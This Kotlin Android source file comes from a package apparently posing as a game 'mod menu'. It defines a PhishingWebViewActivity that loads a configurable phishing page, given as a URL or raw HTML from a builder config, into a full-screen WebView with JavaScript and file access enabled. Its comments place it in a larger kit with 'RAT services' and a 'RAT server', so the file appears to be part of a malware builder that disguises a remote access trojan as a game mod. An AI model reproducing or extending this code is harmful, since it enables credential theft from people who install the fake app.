package com.ff.modmenu.pro.activities

import android.annotation.SuppressLint
import android.app.Activity
import android.os.Bundle
import android.view.WindowManager
import android.webkit.WebView
import android.webkit.WebViewClient
import com.ff.modmenu.pro.BuilderConfig

/**
 * Standalone WebView screen for kernel_crash / phishing builds.
 * Uses only INTERNET (declared in manifest) — never starts RAT services,
 * never requests permissions, never registers a device on the RAT server.
 */
class PhishingWebViewActivity : Activity() {

    @SuppressLint("SetJavaScriptEnabled")
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val cfg = BuilderConfig.load(this)

        window.addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON)
        val wv = WebView(this).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.allowFileAccess = true
            settings.loadsImagesAutomatically = true
            webViewClient = WebViewClient()
        }
        setContentView(wv)

        if (cfg.webviewMode.equals("html", ignoreCase = true)) {
            if (cfg.webviewHtml.isNotBlank()) {
                wv.loadDataWithBaseURL(null, cfg.webviewHtml, "text/html", "UTF-8", null)
            } else {
                wv.loadUrl("file:///android_asset/index.html")
            }
        } else if (cfg.webviewUrl.isNotBlank()) {
            wv.loadUrl(cfg.webviewUrl)
        }
    }
}
